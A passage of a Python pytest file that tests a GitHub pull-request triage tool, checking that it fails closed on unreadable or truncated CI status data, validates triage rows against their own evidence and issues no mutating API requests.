    assert mt.classify_surface_runs([
        _cr(1, "x", "failure", rid=2),
        {"name": "x", "status": "completed", "conclusion": "success",
         "app": {"slug": "github-actions"}, "completed_at": None}])[0] == \
        mt.UNKNOWN


def test_surface_probe_non_measuring_check_does_not_set_the_anchor():
    """`skipped` exercised nothing, so it must not advance the last-production
    time (the #1353 fail-open where a non-measurement moved the anchor)."""
    verdict, anchor, _reds, _pending = mt.classify_surface_runs([
        _cr(1, "test (a)", "skipped", completed="2026-09-27T12:00:00Z"),
        _cr(2, "test (b)", "success", completed="2026-09-27T09:00:00Z"),
    ])
    assert verdict == mt.SURFACE_GREEN
    assert anchor == "2026-09-27T09:00:00Z"


def test_surface_probe_unnamed_runs_are_keyed_per_entry_not_collapsed():
    """An UNNAMED run is classified on its OWN identity (#1353).

    The rail keys an unnamed run by its own per-entry identity as well as
    `(app, name)`, so a newer unnamed non-red cannot SUPERSEDE an older unnamed
    red and discard it before classification. Collapsing every unnamed run into
    one `(app, "(unnamed check)")` group and keeping only the newest id drops
    the red — a surface that reads GREEN where the rail reads RED.
    """
    older_red = {"id": 1, "name": "", "status": "completed",
                 "conclusion": "failure", "app": {"slug": "github-actions"},
                 "started_at": "2026-09-27T09:00:00Z",
                 "completed_at": "2026-09-27T09:05:00Z"}
    newer_green = {"id": 2, "name": "", "status": "completed",
                   "conclusion": "success", "app": {"slug": "github-actions"},
                   "started_at": "2026-09-27T10:00:00Z",
                   "completed_at": "2026-09-27T10:05:00Z"}
    verdict, _anchor, reds, _pending = mt.classify_surface_runs(
        [older_red, newer_green])
    assert verdict == mt.SURFACE_RED
    assert reds == [(mt.UNNAMED_CHECK, "2026-09-27T09:00:00Z")]
    # A single unnamed run is classified too, never dropped.
    assert mt.classify_surface_runs([older_red])[0] == mt.SURFACE_RED


def test_surface_probe_reads_the_legacy_status_half():
    """The rail probes TWO endpoints; a red on the status half is a red."""
    def status(context, state, stamp="2026-09-27T10:00:00Z"):
        return {"context": context, "state": state, "updated_at": stamp}

    verdict, _anchor, reds, _pending = mt.classify_surface_runs(
        [_cr(1, "test (a)", "success")], [status("legacy", "failure")])
    assert verdict == mt.SURFACE_RED
    assert reds == [("legacy", "2026-09-27T10:00:00Z")]
    # An UNNAMED status state is classified, never dropped (#1353).
    assert mt.classify_surface_runs([], [status("", "mystery")])[0] == \
        mt.SURFACE_RED


def test_surface_probe_status_pending_is_not_a_measurement():
    """`pending` is never red AND must not advance the anchor (#1353).

    The combined-status body reports aggregate `pending` for a body carrying
    ZERO statuses, and a pending status's `updated_at` is when it was queued,
    not when anything was measured. Letting it stamp the anchor moved the
    last-production time FORWARD past the real evaluation, so a base red that
    began in between compared as already-measured.
    """
    pending = {"context": "legacy", "state": "pending",
               "updated_at": "2026-09-27T12:00:00Z"}
    measured = {"context": "measured", "state": "success",
                "updated_at": "2026-09-27T09:00:00Z"}
    verdict, anchor, reds, pending_n = mt.classify_surface_runs(
        [], [pending, measured])
    assert verdict == mt.SURFACE_PENDING
    assert reds == [] and pending_n == 1
    assert anchor == "2026-09-27T09:00:00Z"


def test_surface_probe_refuses_a_truncated_enumeration(monkeypatch):
    """A TRUNCATED page is a failure to look, not a clean surface.

    `total_count` is the enumeration's own claim about how many check runs
    exist; a short list against it is a partial read. Task 1's
    `_check_main_gate` fails closed on exactly this, and a partial read here
    would report GREEN/`eligible` for a PR whose red sits on an unread page.
    """
    runs = [_cr(1, "test (a)", "success")]
    monkeypatch.setattr(mt, "fetch_check_runs", lambda sha: (runs, 3))
    monkeypatch.setattr(mt, "fetch_statuses", lambda sha: ([], 0))
    assert mt.surface_probe("a" * 40)[0] == mt.UNKNOWN
    # A missing/None total is unreadable, never "assume complete".
    monkeypatch.setattr(mt, "fetch_check_runs", lambda sha: (runs, None))
    assert mt.surface_probe("a" * 40)[0] == mt.UNKNOWN
    # POSITIVE CONTROL: an agreeing total still reads the surface.
    monkeypatch.setattr(mt, "fetch_check_runs", lambda sha: (runs, 1))
    assert mt.surface_probe("a" * 40)[0] == mt.SURFACE_GREEN


def test_surface_probe_refuses_a_partial_surface(monkeypatch):
    """ONE unread endpoint is a PARTIAL surface, which the rail refuses.

    The rail fetches `/check-runs` and `/status` independently and refuses when
    either could not be read, because the half it could not read is exactly
    where a red would hide (#1261). Returning the readable half as a verdict is
    the fail-open that disarmed §4.6/§4.7.
    """
    runs = [_cr(1, "test (a)", "success")]
    monkeypatch.setattr(mt, "fetch_check_runs", lambda sha: (runs, 1))
    monkeypatch.setattr(mt, "fetch_statuses", lambda sha: (mt.UNKNOWN, mt.UNKNOWN))
    assert mt.surface_probe("a" * 40)[0] == mt.UNKNOWN
    monkeypatch.setattr(mt, "fetch_check_runs", lambda sha: (mt.UNKNOWN, mt.UNKNOWN))
    monkeypatch.setattr(mt, "fetch_statuses", lambda sha: ([], 0))
    assert mt.surface_probe("a" * 40)[0] == mt.UNKNOWN
    # BOTH unreadable is UNREADABLE (also a refusal, never GREEN).
    monkeypatch.setattr(mt, "fetch_statuses", lambda sha: (mt.UNKNOWN, mt.UNKNOWN))
    assert mt.surface_probe("a" * 40)[0] == mt.UNKNOWN


def test_newest_status_keeps_the_earlier_entry_on_a_tie_and_supersedes_later():
    """The legacy-status newest rule is `stamp > best`, STRICTLY.

    The rail keeps the entry it saw FIRST on an equal stamp, so a tie must not
    be resolved by list order: with `failure` first and `success` second at the
    SAME stamp, `>=` would let the green supersede the red and the status half
    would read GREEN. A LATER stamp legitimately supersedes.
    """
    def status(state, stamp):
        return {"context": "legacy", "state": state, "updated_at": stamp}

    tied = [status("failure", "2026-09-27T10:00:00Z"),
            status("success", "2026-09-27T10:00:00Z")]
    verdict, _anchor, reds, _pending = mt.classify_surface_runs([], tied)
    assert verdict == mt.SURFACE_RED
    assert reds == [("legacy", "2026-09-27T10:00:00Z")]
    later = [status("failure", "2026-09-27T09:00:00Z"),
             status("success", "2026-09-27T10:00:00Z")]
    assert mt.classify_surface_runs([], later)[0] == mt.SURFACE_GREEN


def test_surface_probe_refuses_a_truncated_status_enumeration(monkeypatch):
    """The status half is reconciled against its own total too."""
    monkeypatch.setattr(mt, "fetch_check_runs", lambda sha: ([], 0))
    monkeypatch.setattr(mt, "fetch_statuses",
                        lambda sha: ([{"context": "c", "state": "success"}], 5))
    assert mt.surface_probe("a" * 40)[0] == mt.UNKNOWN
    # A MISSING/non-numeric status total is unreadable, exactly as it is on the
    # check-run half — the two endpoints are reconciled by the same rule.
    monkeypatch.setattr(mt, "fetch_statuses",
                        lambda sha: ([{"context": "c", "state": "success"}],
                                     None))
    assert mt.surface_probe("a" * 40)[0] == mt.UNKNOWN
    monkeypatch.setattr(mt, "fetch_statuses",
                        lambda sha: ([{"context": "c", "state": "success"}],
                                     True))
    assert mt.surface_probe("a" * 40)[0] == mt.UNKNOWN


def test_fetch_statuses_reports_an_unreadable_body(monkeypatch):
    """The reader that decides whether the consumer ever sees UNKNOWN.

    A `_gh_api` failure returns the string sentinel, so the first two cases are
    one guard, not two: any non-dict body is UNKNOWN. The distinction that
    matters is the LAST pair — an EMPTY status list is a successful read of a
    surface with no statuses, not an unreadable endpoint.
    """
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: mt.UNKNOWN)
    assert mt.fetch_statuses("a" * 40) == (mt.UNKNOWN, mt.UNKNOWN)
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: "not-a-dict")
    assert mt.fetch_statuses("a" * 40) == (mt.UNKNOWN, mt.UNKNOWN)
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: {"statuses": "x"})
    assert mt.fetch_statuses("a" * 40) == (mt.UNKNOWN, mt.UNKNOWN)
    monkeypatch.setattr(mt, "_gh_api",
                        lambda *a, **k: {"statuses": [], "total_count": 0})
    assert mt.fetch_statuses("a" * 40) == ([], 0)
    one = [{"context": "c", "state": "success"}]
    monkeypatch.setattr(mt, "_gh_api",
                        lambda *a, **k: {"statuses": one, "total_count": 1})
    assert mt.fetch_statuses("a" * 40) == (one, 1)


def test_run_event_resolves_the_first_run_id_in_the_url(monkeypatch):
    """`_run_event` resolves the FIRST `/runs/<N>` in the url.

    The id is a RUN id, so only digits may be taken from it: a URL whose
    segment is not all digits resolves to nothing, which BLOCKS rather than
    resolving some other endpoint.
    """
    seen = []

    def fake_api(path, *a, **k):
        seen.append(path)
        return {"event": "salvage"}

    monkeypatch.setattr(mt, "_gh_api", fake_api)
    assert mt._run_event(
        "https://github.com/o/r/actions/runs/111/job/2?x=/runs/222") == \
        "salvage"
    assert seen == [f"repos/{mt.OWNER_REPO}/actions/runs/111"]
    # A non-numeric segment is NOT a run id — no call is made at all.
    seen.clear()
    assert mt._run_event("https://github.com/o/r/actions/runs/abc") == \
        mt.UNKNOWN
    assert seen == []
    # A URL with no run id is UNKNOWN, and UNKNOWN blocks.
    assert mt._run_event("https://example.com/job/2") == mt.UNKNOWN
    assert mt._run_event("") == mt.UNKNOWN
    assert seen == []


def test_stale_by_clock_refuses_a_red_that_started_after_the_anchor():
    clock = [(mt._parse_ts("2026-09-27T10:45:26Z"), "test (b)",
              "2026-09-27T10:45:26Z")]
    assert mt._stale_by_clock("2026-09-27T09:15:12Z", clock) == (
        True, "test (b)", "2026-09-27T10:45:26Z")
    assert mt._stale_by_clock("2026-09-27T11:00:00Z", clock) == (
        False, None, None)


def test_stale_by_clock_refuses_on_an_unreadable_red_start():
    clock = [(None, "test (b)", "not-a-time")]
    assert mt._stale_by_clock("2026-09-27T11:00:00Z", clock)[0] is True


def test_stale_by_clock_refuses_when_the_surface_has_no_anchor():
    clock = [(mt._parse_ts("2026-09-27T10:45:26Z"), "test (b)",
              "2026-09-27T10:45:26Z")]
    assert mt._stale_by_clock(None, clock)[0] is True
    # §4.6 is RED-RELATIVE: a GREEN base is a POSITIVE "nothing to measure".
    assert mt._stale_by_clock(None, []) == (False, None, None)


@pytest.mark.parametrize("verdict,stale,evidence", [
    (mt.SURFACE_GREEN, False, FRESH_EVIDENCE),
    (mt.SURFACE_GREEN, True, STALE_EVIDENCE),
    (mt.SURFACE_GREEN, True, MERGE_REF_EVIDENCE),
    (mt.SURFACE_RED, False, RED_EVIDENCE),
    (mt.SURFACE_PENDING, False, PENDING_EVIDENCE),
])
def test_surface_evidence_round_trips(verdict, stale, evidence):
    assert mt.surface_from_evidence(evidence) == (verdict, stale)


@pytest.mark.parametrize("bad", [
    "", "   ", "GREEN", "verdict=MAYBE; stale=0",
    "verdict=GREEN", "verdict=GREEN; stale=maybe",
    "verdict=GREEN; stale=0",                  # no production time
    "verdict=GREEN; stale=1",                  # names WHAT it failed to measure
    "verdict=GREEN; produced=x",               # no stale verdict at all
    "verdict=GREEN; stale=0; produced=x; verdict=RED",   # duplicate keys
])
def test_surface_evidence_hand_written_forms_are_unknown(bad):
    assert mt.surface_from_evidence(bad) == (mt.UNKNOWN, mt.UNKNOWN)


def test_collect_triage_stale_surface_refuses_a_failed_surface(monkeypatch):
    """An unreadable surface must refuse the read, never pass as fresh."""
    prs = [{"number": 1, "head": {"sha": "a" * 40}}]
    monkeypatch.setattr(mt, "surface_probe",
                        lambda sha: (mt.UNKNOWN, None, [], 0))
    assert mt.collect_triage_stale_surface(
        prs, base=("b" * 40, [("test (b)", "2026-09-27T10:45:26Z")])) is None


def test_surface_evidence_round_trips_an_unreadable_base_red_start():
    """§4.6's UNREADABLE-TIME arm must round-trip its own evidence.

    A base red whose `started_at` cannot be parsed makes §4.6 refuse with no
    timestamp to cite. If the producer then emitted `stale=1` with neither a
    timestamp nor a marker, the parser (rightly) called it UNKNOWN, validation
    rejected the WHOLE read, and the documented `re_measure` row was
    unreachable — one unreadable start hard-failed the sweep. The arm is named
    explicitly instead.
    """
    evidence = mt.build_surface_evidence(
        mt.SURFACE_GREEN, produced="2026-09-27T09:00:00Z", stale=True,
        base_red_started=None, red="test (b)")
    assert "base_red_unreadable=1" in evidence
    assert mt.surface_from_evidence(evidence) == (mt.SURFACE_GREEN, True)
    # And the row it produces is the stale-green class, not `eligible`.
    assert mt._surface_bucket(*mt.surface_from_evidence(evidence)) == \
        "re_measure"
    # A timestamped red still cites the timestamp, not the marker.
    timed = mt.build_surface_evidence(
        mt.SURFACE_GREEN, produced="2026-09-27T09:00:00Z", stale=True,
        base_red_started="2026-09-27T10:45:26Z", red="test (b)")
    assert "base_red_unreadable" not in timed
    assert mt.surface_from_evidence(timed) == (mt.SURFACE_GREEN, True)


def test_collect_triage_stale_surface_47_unreadable_parent_refuses(monkeypatch):
    """§4.7 on a RED base FAILS CLOSED when the parent cannot be read.

    With the base red and §4.6 not firing, §4.7 is the sweep's remaining
    certification that the green was measured against the tree the merge will
    produce. The rail refuses an unreadable parent ("I did not look is never a
    green"); falling through would emit `verdict=GREEN; stale=0` — the rail's
    ACCEPT class — for a PR the rail blocks.
    """
    prs = [{"number": 1, "head": {"sha": "a" * 40}}]
    monkeypatch.setattr(mt, "surface_probe",
                        lambda sha: (mt.SURFACE_GREEN, "2026-09-27T11:00:00Z",
                                     [], 0))
    monkeypatch.setattr(mt, "merge_ref_base_parent", lambda pr: mt.UNKNOWN)
    assert mt.collect_triage_stale_surface(
        prs, base=("b" * 40, [("test (b)", "2026-09-27T10:45:26Z")])) is None
    # POSITIVE CONTROL: a READABLE parent that matches the base head still
    # certifies the green as fresh — the refusal is about the read, not the
    # base being red.
    monkeypatch.setattr(mt, "merge_ref_base_parent", lambda pr: "b" * 40)
    fresh = ("verdict=GREEN; stale=0; produced=2026-09-27T11:00:00Z")
    assert mt.collect_triage_stale_surface(
        prs, base=("b" * 40,
                   [("test (b)", "2026-09-27T10:45:26Z")])) == {1: fresh}
    # A GREEN base never consults §4.7 at all, so an unreadable parent there is
    # not a refusal — there is nothing a green base could have failed to
    # measure.
    monkeypatch.setattr(mt, "merge_ref_base_parent", lambda pr: mt.UNKNOWN)
    assert mt.collect_triage_stale_surface(prs, base=("b" * 40, [])) == \
        {1: fresh}


def test_base_reds_exempt_a_non_code_event(monkeypatch):
    """A `schedule`/`issues` red does not enter §4.6's BASE clock.

    The rail probes the base with `allow_noncode=1`: such a run measures no
    revision, and blocking on it would refuse every merge whenever the cron
    lanes are red. An UNRESOLVED event still blocks — the exemption is decided
    by the surface, never granted by default.
    """
    runs = [_cr(1, "cron-lane", "failure",
                html_url="https://github.com/o/r/actions/runs/11/job/1"),
            _cr(2, "test (b)", "failure",
                html_url="https://github.com/o/r/actions/runs/22/job/1")]
    events = {11: "schedule", 22: "pull_request"}

    def fake_api(path, *a, **k):
        if path.endswith("/commits/main"):
            return {"sha": "c" * 40}
        match = re.search(r"/actions/runs/(\d+)$", path)
        if match:
            return {"event": events.get(int(match.group(1)), "")}
        return mt.UNKNOWN

    monkeypatch.setattr(mt, "_gh_api", fake_api)
    monkeypatch.setattr(mt, "fetch_check_runs", lambda sha: (runs, 2))
    monkeypatch.setattr(mt, "fetch_statuses", lambda sha: ([], 0))
    assert mt.base_blocking_reds() == (
        "c" * 40, [("test (b)", "2026-09-27T10:00:00Z")])
    # AN UNRESOLVED EVENT BLOCKS: defaulting to exempt would be a fail-open.
    events = {}
    assert mt.base_blocking_reds() == (
        "c" * 40,
        [("cron-lane", "2026-09-27T10:00:00Z"),
         ("test (b)", "2026-09-27T10:00:00Z")])


def test_base_reds_never_run_resolve_a_legacy_commit_status(monkeypatch):
    """A status red's `target_url` must not inherit an exempting event.

    A commit status's URL is the app's OWN arbitrary link: a `/runs/<N>` inside
    it names SOME run, not the run that produced the row, and a status has no
    triggering Actions event at all. The rail clears the run id for a
    `commit-status` app so such a red stays code-measuring and blocks (#1446).
    """
    statuses = [{"context": "legacy", "state": "failure",
                 "updated_at": "2026-09-27T10:00:00Z",
                 "target_url": "https://github.com/o/r/actions/runs/11"}]

    def fake_api(path, *a, **k):
        if path.endswith("/commits/main"):
            return {"sha": "c" * 40}
        return {"event": "schedule"}

    monkeypatch.setattr(mt, "_gh_api", fake_api)
    monkeypatch.setattr(mt, "fetch_check_runs", lambda sha: ([], 0))
    monkeypatch.setattr(mt, "fetch_statuses", lambda sha: (statuses, 1))
    assert mt.base_blocking_reds() == (
        "c" * 40, [("legacy", "2026-09-27T10:00:00Z")])


def test_no_languish_refuses_a_bucket_label_hidden_in_classification():
    """A bucket word in the LEGACY column is a bucket claim, and is checked.

    `_excluded` reads EITHER classification column, so both are exclusion
    channels. A row declaring `classification:"draft"` with `draft:false`
    excluded a moveless PR while the same row written with `bucket` was
    refused. The legacy column's OWN vocabulary (`open`) is not a bucket and
    has nothing to re-derive against, so it is left alone.
    """
    hidden = [{"number": i, "classification": "draft", "draft": False,
               "conflict": False, "moved_in_window": False}
              for i in range(12)]
    assert run_check(
        "no-languish",
        json={"items": hidden, "total_count": 12, "read_ok": True,
              "window_days": 7},
        require_complete=True) == 2
    # The legacy `open` vocabulary is untouched — it is not a bucket word.
    legacy = [{"number": i, "classification": "open",
               "moved_in_window": False} for i in range(12)]
    assert run_check(
        "no-languish",
        json={"items": legacy, "total_count": 12, "read_ok": True,
              "window_days": 7},
        require_complete=True) == 1


def test_collect_triage_stale_surface_green_base_is_fresh(monkeypatch):
    prs = [{"number": 1, "head": {"sha": "a" * 40}}]
    monkeypatch.setattr(mt, "surface_probe",
                        lambda sha: (mt.SURFACE_GREEN, "2026-09-27T00:00:00Z",
                                     [], 0))
    out = mt.collect_triage_stale_surface(prs, base=("b" * 40, []))
    assert out == {1: FRESH_EVIDENCE}


def test_collect_triage_stale_surface_46_fires_and_skips_47(monkeypatch):
    """§4.6 already refused, so §4.7's extra call must not be spent."""
    prs = [{"number": 1, "head": {"sha": "a" * 40},
            "merge_commit_sha": "c" * 40}]
    monkeypatch.setattr(mt, "surface_probe",
                        lambda sha: (mt.SURFACE_GREEN, "2026-09-25T00:00:00Z",
                                     [], 0))
    called = []
    monkeypatch.setattr(mt, "merge_ref_base_parent",
                        lambda pr: called.append(pr["number"]) or mt.UNKNOWN)
    out = mt.collect_triage_stale_surface(
        prs, base=("b" * 40, [("test (b)", "2026-09-27T10:45:26Z")]))
    assert out[1] == STALE_EVIDENCE
    assert called == []


def test_collect_triage_stale_surface_47_catches_a_lagging_merge_ref(monkeypatch):
    """A green produced AFTER the red, but evaluated against an OLDER base:
    §4.6's ordering rule cannot see it, so §4.7's parent comparison must."""
    prs = [{"number": 1, "head": {"sha": "a" * 40},
            "merge_commit_sha": "c" * 40}]
    monkeypatch.setattr(mt, "surface_probe",
                        lambda sha: (mt.SURFACE_GREEN, "2026-09-27T11:00:00Z",
                                     [], 0))
    monkeypatch.setattr(mt, "merge_ref_base_parent", lambda pr: "f" * 40)
    out = mt.collect_triage_stale_surface(
        prs, base=("b" * 40, [("test (b)", "2026-09-27T10:45:26Z")]))
    assert out[1] == ("verdict=GREEN; stale=1; produced=2026-09-27T11:00:00Z; "
                      "merge_ref_base=" + "f" * 40 + "; base_head="
                      + "b" * 40)


def test_collect_triage_stale_surface_records_a_red_surface(monkeypatch):
    prs = [{"number": 1, "head": {"sha": "a" * 40}}]
    monkeypatch.setattr(mt, "surface_probe", lambda sha: (
        mt.SURFACE_RED, "2026-09-27T09:00:00Z",
        [("python-ci-gate", "2026-09-27T08:00:00Z")], 0))
    out = mt.collect_triage_stale_surface(prs, base=("b" * 40, []))
    assert out[1] == RED_EVIDENCE


def test_triage_rows_carry_both_new_surface_buckets(monkeypatch):
    prs = [{"number": 1, "draft": False, "title": "a (#10)",
            "head": {"ref": "fix/10-a"}},
           {"number": 2, "draft": False, "title": "b (#11)",
            "head": {"ref": "fix/11-b"}}]
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: prs)
    monkeypatch.setattr(mt, "collect_triage_conflicts",
                        lambda *a, **k: {1: (False, []), 2: (False, [])})
    monkeypatch.setattr(mt, "collect_triage_stale_surface",
                        lambda *a, **k: {1: STALE_EVIDENCE, 2: RED_EVIDENCE})
    monkeypatch.setattr(mt, "open_pr_total", lambda: 2)
    monkeypatch.setattr(mt, "load_triage_owner_evidence", lambda *a, **k: {})
    rows, total = mt._triage_rows()
    assert total == 2
    assert [r["bucket"] for r in rows] == ["re_measure", "blocked"]
    assert rows[0]["eligible"] is False and rows[1]["eligible"] is False
    assert mt.validate_triage_rows(rows, total_count=2, min_population=1) == []


def test_validate_rejects_a_bucket_that_disagrees_with_its_evidence():
    """A bucket is re-derived from the row's OWN evidence, not trusted."""
    row = _row(_pr(9999), conflict=False)
    row["bucket"] = "re_measure"          # fresh evidence says otherwise
    row["eligible"] = False
    assert any("first match" in e for e in
               mt.validate_triage_rows([row], total_count=1, min_population=1))
    stale = _row(_pr(9999), conflict=False, surface=mt.SURFACE_GREEN,
                 stale=True, evidence=STALE_EVIDENCE)
    assert stale["bucket"] == "re_measure"
    assert mt.validate_triage_rows([stale], total_count=1,
                                   min_population=1) == []
    # A malformed evidence string cannot certify ANY surface-conditioned bucket.
    broken = _row(_pr(9999), conflict=False)
    broken["surface_evidence"] = "verdict=GREEN; stale=0"
    errors = mt.validate_triage_rows([broken], total_count=1, min_population=1)
    assert any("well-formed" in e for e in errors), errors


@pytest.mark.parametrize("draft,conflict", [
    (mt.UNKNOWN, False), (mt.UNKNOWN, True), (False, mt.UNKNOWN),
    (None, False), ("yes", False),
    # a non-bool CONFLICT must not fall through to `eligible` either
    (False, None), (False, "yes"), (False, 1), (False, 0), (False, {}),
])
def test_undecidable_inputs_are_never_eligible(draft, conflict):
    assert mt.classify_bucket(9999, draft=draft, conflict=conflict) == mt.UNKNOWN


def test_an_observed_draft_is_a_draft_even_with_an_unknown_conflict():
    # `draft` is OBSERVED True: it decides before the unprobed conflict does.
    assert mt.classify_bucket(9999, draft=True, conflict=mt.UNKNOWN) == "draft"


def test_dead_weight_requires_positive_evidence():
    # A PR whose work is not provably on main must NOT be placed in dead_weight.
    assert mt.classify_bucket(424242, draft=True, conflict=False) == "draft"
    assert mt.build_triage_row(_pr(424242, draft=True), conflict=False)[
        "superseded_by"] == mt.UNKNOWN


def test_validate_rejects_an_unsupported_dead_weight_and_a_lying_boolean():
    # A dead_weight bucket with no superseded_by evidence is not a disposition.
    row = mt.build_triage_row(_pr(5453, draft=True), conflict=True)
    row["superseded_by"] = mt.UNKNOWN
    assert any("no superseded_by evidence" in e
               for e in mt.validate_triage_rows([row], total_count=1,
                                                min_population=1))
    # A boolean column that disagrees with its own source set is a lie.
    row = mt.build_triage_row(_pr(9999), conflict=False)
    row["hard_stop"] = True
    assert any("hard_stop disagrees" in e
               for e in mt.validate_triage_rows([row], total_count=1,
                                                min_population=1))
    row = mt.build_triage_row(_pr(9999), conflict=False)
    row["terminal_decision"] = True
    assert any("terminal_decision disagrees" in e
               for e in mt.validate_triage_rows([row], total_count=1,
                                                min_population=1))


def test_validate_rejects_an_unlabelled_or_unsupported_owner():
    row = mt.build_triage_row(_pr(), conflict=False, owner=None,
                              owner_evidence="branch=x")
    assert any("neither UNKNOWN nor a label" in e
               for e in mt.validate_triage_rows([row], total_count=1,
                                                min_population=1))
    # A resolved owner must carry the session+branch+first-message evidence.
    row = mt.build_triage_row(_pr(), conflict=False, owner="session:abc",
                              owner_evidence="")
    assert any("carries no owner_evidence" in e
               for e in mt.validate_triage_rows([row], total_count=1,
                                                min_population=1))
    row = mt.build_triage_row(_pr(), conflict=False, owner="session:abc",
                              owner_evidence="a lane asserted it")
    assert any("missing 'branch='" in e
               for e in mt.validate_triage_rows([row], total_count=1,
                                                min_population=1))
    row = mt.build_triage_row(_pr(), conflict=False, owner="session:abc",
                              owner_evidence="branch=x; session=; first_msg=y")
    assert any("missing 'session='" in e
               for e in mt.validate_triage_rows([row], total_count=1,
                                                min_population=1))


def test_validate_rejects_a_null_owner_from_a_null_evidence_field(monkeypatch):
    # A JSON `null` owner must normalise to UNKNOWN, never survive as `None`.
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: [
        {"number": 1, "draft": False, "title": "a (#2)",
         "head": {"ref": "fix/2-a"}}])
    monkeypatch.setattr(mt, "collect_triage_conflicts",
                        lambda *a, **k: {1: (False, [])})
    monkeypatch.setattr(mt, "collect_triage_stale_surface",
                        lambda *a, **k: {1: FRESH_EVIDENCE})
    monkeypatch.setattr(mt, "open_pr_total", lambda: 1)
    monkeypatch.setattr(mt, "load_triage_owner_evidence",
                        lambda *a, **k: {1: {"owner": None,
                                             "owner_evidence": None}})
    rows, _total = mt._triage_rows()
    assert rows[0]["owner"] == mt.UNKNOWN
    assert rows[0]["owner_evidence"] == mt.UNKNOWN


def test_validate_rejects_an_unknown_bucket_as_non_clean():
    row = mt.build_triage_row(_pr(), conflict=mt.UNKNOWN)
    errors = mt.validate_triage_rows([row], total_count=1, min_population=1)
    assert any("is not one of the buckets" in e for e in errors), errors
def test_validate_rejects_a_bucket_that_is_not_the_first_match():
    row = mt.build_triage_row(_pr(9999), conflict=True)
    row["bucket"] = "eligible"          # a lie about a conflicted PR
    row["eligible"] = True
    errors = mt.validate_triage_rows([row], total_count=1, min_population=1)
    assert any("first match" in e for e in errors), errors


def test_validate_rejects_missing_and_extra_schema_keys():
    row = mt.build_triage_row(_pr(), conflict=False)
    missing = {k: v for k, v in row.items() if k != "owner_evidence"}
    assert any("schema keys differ" in e
               for e in mt.validate_triage_rows([missing], min_population=1))
    extra = {**row, "surprise": 1}
    assert any("schema keys differ" in e
               for e in mt.validate_triage_rows([extra], min_population=1))


def test_validate_rejects_owner_equal_to_the_shared_author_login():
    row = mt.build_triage_row(_pr(), conflict=False,
                              owner=mt.FLEET_AUTHOR_LOGIN,
                              owner_evidence="author=@me")
    errors = mt.validate_triage_rows([row], total_count=1, min_population=1)
    assert any("shared PR-author login" in e for e in errors), errors


def test_validate_accepts_a_session_owner_and_independent_booleans():
    row = _row(
        _pr(5136, draft=True), conflict=True, conflicted_paths=["a.txt"],
        owner="session:0123456789ab",
        owner_evidence="branch=fix/20-h; session=0123456789ab; first_msg=...")
    assert mt.validate_triage_rows([row], total_count=1, min_population=1) == []
    assert row["draft"] is True and row["hard_stop"] is True


def test_validate_reconciles_counts_and_enforces_the_population_floor():
    rows = [_row(_pr(), conflict=False)]
    assert any("reconcile" in e
               for e in mt.validate_triage_rows(rows, total_count=5,
                                                min_population=1))
    assert any("floor" in e
               for e in mt.validate_triage_rows(rows, total_count=1))
    assert mt.validate_triage_rows(rows, total_count=1, min_population=1) == []


def test_validate_rejects_non_boolean_columns():
    row = mt.build_triage_row(_pr(), conflict=False)
    row["draft"] = "false"
    errors = mt.validate_triage_rows([row], total_count=1, min_population=1)
    assert any("draft is not boolean" in e for e in errors), errors


def test_triage_issues_no_mutating_request(monkeypatch):
    """`--triage` must issue no mutating request (mocked transport)."""
    prs = [{"number": i, "draft": False, "title": f"x (#{i})",
            "head": {"ref": f"fix/{i}-x"}} for i in range(1, 13)]
    gh_calls = []
    real_run = mt.subprocess.run

    def fake_run(cmd, **kwargs):
        if isinstance(cmd, (list, tuple)) and len(cmd) >= 2 and cmd[0] == "gh":
            gh_calls.append(list(cmd))
            return SimpleNamespace(returncode=0,
                                   stdout=_json.dumps([prs]), stderr="")
        return real_run(cmd, **kwargs)

    monkeypatch.setattr(mt.subprocess, "run", fake_run)
    monkeypatch.setattr(mt, "collect_triage_conflicts", lambda *a, **k: {})
    monkeypatch.setattr(mt, "collect_triage_stale_surface",
                        lambda *a, **k: {i: FRESH_EVIDENCE for i in range(1, 13)})
    monkeypatch.setattr(mt, "open_pr_total", lambda: 12)
    monkeypatch.setattr(mt, "load_triage_owner_evidence", lambda *a, **k: {})
    rows, total = mt._triage_rows()
    assert len(rows) == 12 and total == 12
    assert gh_calls, "the enumeration must go through gh"
    mutating = ("-X", "--method", "-f", "--field", "--raw-field", "--input",
                "POST", "PATCH", "PUT", "DELETE")
    for call in gh_calls:
        assert call[0] == "gh" and call[1] == "api", call
        assert not any(token in call for token in mutating), call
        assert any("pulls?state=open" in part for part in call), call


def test_triage_refuses_a_failed_conflict_sweep(monkeypatch):
    """A FAILED conflict sweep must refuse the whole read, not read as empty."""
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: [{"number": 1, "draft": False}])
    monkeypatch.setattr(mt, "collect_triage_conflicts", lambda *a, **k: None)
    assert mt._triage_rows() == (None, 0)


def test_triage_enumeration_failure_is_none(monkeypatch):
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: mt.UNKNOWN)
    assert mt._triage_rows() == (None, 0)
    assert mt.collect_triage_conflicts() is None


def test_triage_refuses_a_truncated_enumeration(monkeypatch):
    """A partial page that reconciles only against ITSELF is a silent truncation.

    The independent total is read AFTER the surface sweep, so the surface must
    be stubbed out here — otherwise `_triage_rows` refuses at the surface gate
    and this test passes without ever reaching the reconciliation it names.
    """
    prs = [{"number": i, "draft": False} for i in range(5)]
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: prs)
    monkeypatch.setattr(mt, "collect_triage_conflicts", lambda *a, **k: {})
    monkeypatch.setattr(mt, "load_triage_owner_evidence", lambda *a, **k: {})
    monkeypatch.setattr(
        mt, "collect_triage_stale_surface",
        lambda *a, **k: {p["number"]: FRESH_EVIDENCE for p in prs})
    # POSITIVE CONTROL: with a total that AGREES, the same read must succeed —
    # so the refusals below cannot be satisfied by an earlier gate.
    monkeypatch.setattr(mt, "open_pr_total", lambda: len(prs))
    rows, total = mt._triage_rows()
    assert rows is not None and total == len(prs)
    # The API says there are 9 open PRs; the enumeration returned 5.
    monkeypatch.setattr(mt, "open_pr_total", lambda: 9)
    assert mt._triage_rows() == (None, 0)
    # An unreadable independent total is UNKNOWN, never "assume complete".
    monkeypatch.setattr(mt, "open_pr_total", lambda: mt.UNKNOWN)
    assert mt._triage_rows() == (None, 0)


def test_validate_binds_dead_weight_evidence_to_the_verified_claim():
